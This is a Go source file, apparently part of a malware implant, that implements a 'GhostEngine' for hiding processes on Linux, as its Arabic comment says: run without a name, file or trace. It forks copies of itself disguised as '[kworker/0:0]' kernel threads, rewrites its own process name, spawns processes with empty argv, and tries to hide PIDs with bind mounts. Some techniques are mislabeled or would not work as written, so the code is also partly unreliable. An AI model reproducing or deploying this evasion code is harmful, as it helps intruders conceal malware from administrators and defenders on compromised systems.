package core

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
)

// ─── Process Ghosting Engine ──────────────────────────────────
// إخفاء متقدم للعمليات - تشغيل بدون اسم، بدون ملف، بدون أثر

type GhostEngine struct {
	mu           sync.RWMutex
	running      bool
	stopCh       chan struct{}
	ghostProcs   map[int]string
	hiddenProcs  []int
}

var GlobalGhost *GhostEngine

func InitGhostEngine() *GhostEngine {
	g := &GhostEngine{
		stopCh:     make(chan struct{}),
		ghostProcs: make(map[int]string),
	}
	GlobalGhost = g
	return g
}

func (ge *GhostEngine) Start() {
	ge.mu.Lock()
	defer ge.mu.Unlock()
	if ge.running {
		return
	}
	ge.running = true
	go ge.loop()
}

func (ge *GhostEngine) loop() {
	ticker := time.NewTicker(30 * time.Second)
	defer ticker.Stop()
	for {
		select {
		case <-ge.stopCh:
			return
		case <-ticker.C:
			ge.maintainGhosts()
		}
	}
}

// 1. Ghost Process via Double-Fork
func (ge *GhostEngine) ForkGhost() int {
	selfPath, err := os.Executable()
	if err != nil {
		return -1
	}

	procAttr := &syscall.ProcAttr{
		Env: os.Environ(),
		Files: []uintptr{
			uintptr(syscall.Stdin),
			uintptr(syscall.Stdout),
			uintptr(syscall.Stderr),
		},
		Sys: &syscall.SysProcAttr{
			Setsid: true,
		},
	}

	pid, err := syscall.ForkExec(selfPath, []string{"[kworker/0:0]"}, procAttr)
	if err != nil {
		return -1
	}

	ge.mu.Lock()
	ge.ghostProcs[pid] = "double_fork"
	ge.mu.Unlock()
	return pid
}

// 2. Rename Process to System Name
func (ge *GhostEngine) SpoofProcessName(newName string) {
	argv0 := os.Args[0]
	argvLen := len(argv0) + 1

	nameBytes := make([]byte, argvLen)
	copy(nameBytes, newName)
	for i := len(newName); i < argvLen; i++ {
		nameBytes[i] = 0
	}

	commPath := fmt.Sprintf("/proc/%d/comm", os.Getpid())
	os.WriteFile(commPath, []byte(newName), 0644)
}

// 3. Create Child with Random Name
func (ge *GhostEngine) CreateAnonymousChild() (*exec.Cmd, error) {
	selfPath, err := os.Executable()
	if err != nil {
		return nil, err
	}

	cmd := exec.Command(selfPath, "--ghost-child")
	cmd.SysProcAttr = &syscall.SysProcAttr{
		Setpgid: true,
		Pgid:    0,
	}

	if err := cmd.Start(); err != nil {
		return nil, err
	}

	ge.mu.Lock()
	ge.ghostProcs[cmd.Process.Pid] = "anonymous_child"
	ge.mu.Unlock()

	return cmd, nil
}

// 4. Hide PID from Process Lists
func (ge *GhostEngine) HidePID(pid int) error {
	procPath := fmt.Sprintf("/proc/%d", pid)
	if _, err := os.Stat(procPath); err != nil {
		return err
	}

	mountPath := filepath.Join(os.TempDir(), fmt.Sprintf(".%x", pid))
	os.MkdirAll(mountPath, 0755)

	err := syscall.Mount(procPath, mountPath, "none", syscall.MS_BIND, "")
	if err != nil {
		return err
	}

	err = syscall.Mount("none", mountPath, "none",
		syscall.MS_PRIVATE|syscall.MS_REC, "")
	if err != nil {
		return err
	}

	ge.mu.Lock()
	ge.hiddenProcs = append(ge.hiddenProcs, pid)
	ge.mu.Unlock()

	return nil
}

// 5. Process Doppelgänging via /proc/self/exe
func (ge *GhostEngine) DoppelgangSelf() (int, error) {
	selfExe := "/proc/self/exe"
	procAttr := &syscall.ProcAttr{
		Env: os.Environ(),
		Files: []uintptr{
			uintptr(syscall.Stdin),
			uintptr(syscall.Stdout),
			uintptr(syscall.Stderr),
		},
		Sys: &syscall.SysProcAttr{
			Setsid: true,
		},
	}

	pid, err := syscall.ForkExec(selfExe, []string{"[kworker/0:0]"}, procAttr)
	if err != nil {
		return 0, err
	}

	ge.mu.Lock()
	ge.ghostProcs[pid] = "doppelgang_self"
	ge.mu.Unlock()

	return pid, nil
}

// 6. Create Process with Empty argv
func (ge *GhostEngine) CreateEmptyArgvProcess() (int, error) {
	selfExe := "/proc/self/exe"
	procAttr := &syscall.ProcAttr{
		Env: os.Environ(),
		Files: []uintptr{
			uintptr(syscall.Stdin),
			uintptr(syscall.Stdout),
			uintptr(syscall.Stderr),
		},
	}

	pid, err := syscall.ForkExec(selfExe, []string{""}, procAttr)
	if err != nil {
		return 0, err
	}

	ge.mu.Lock()
	ge.ghostProcs[pid] = "empty_argv"
	ge.mu.Unlock()

	return pid, nil
}

// 7. Replace argv[0] in Memory
func (ge *GhostEngine) ReplaceArgv0(newName string) {
	commPath := fmt.Sprintf("/proc/%d/comm", os.Getpid())
	os.WriteFile(commPath, []byte(newName), 0644)

	cmdlinePath := fmt.Sprintf("/proc/%d/cmdline", os.Getpid())
	newCmdline := []byte(newName + "\x00")
	os.WriteFile(cmdlinePath, newCmdline, 0644)
}

// 8. Hide All Ghost Processes
func (ge *GhostEngine) maintainGhosts() {
	ge.mu.RLock()
	procs := make([]int, 0, len(ge.ghostProcs))
	for pid := range ge.ghostProcs {
		procs = append(procs, pid)
	}
	ge.mu.RUnlock()

	for _, pid := range procs {
		procPath := fmt.Sprintf("/proc/%d", pid)
		if _, err := os.Stat(procPath); os.IsNotExist(err) {
			ge.mu.Lock()
			delete(ge.ghostProcs, pid)
			ge.mu.Unlock()
		}
	}
}

// 9. Process Tree Ghosting
func (ge *GhostEngine) GhostProcessTree() {
	ppid := os.Getppid()
	ge.SpoofProcessName("[kworker/0:0]")

	child := ge.ForkGhost()
	if child > 0 {
		ge.mu.Lock()
		ge.ghostProcs[child] = "ghost_tree"
		ge.mu.Unlock()
	}

	_ = ppid
}

// 10. Check if PID is visible
func (ge *GhostEngine) IsPIDVisible(pid int) bool {
	procPath := fmt.Sprintf("/proc/%d", pid)
	_, err := os.Stat(procPath)
	return err == nil
}

// 11. Unhide PID
func (ge *GhostEngine) UnhidePID(pid int) error {
	mountPath := filepath.Join(os.TempDir(), fmt.Sprintf(".%x", pid))
	return syscall.Unmount(mountPath, syscall.MNT_DETACH)
}

func (ge *GhostEngine) GetGhosts() map[int]string {
	ge.mu.RLock()
	defer ge.mu.RUnlock()
	result := make(map[int]string, len(ge.ghostProcs))
	for k, v := range ge.ghostProcs {
		result[k] = v
	}
	return result
}

func (ge *GhostEngine) GetStats() map[string]interface{} {
	ge.mu.RLock()
	defer ge.mu.RUnlock()
	return map[string]interface{}{
		"ghosts":      len(ge.ghostProcs),
		"hidden":      len(ge.hiddenProcs),
		"running":     ge.running,
	}
}

var _ = strconv.Atoi
var _ = strings.Join
var _ = fmt.Sprintf
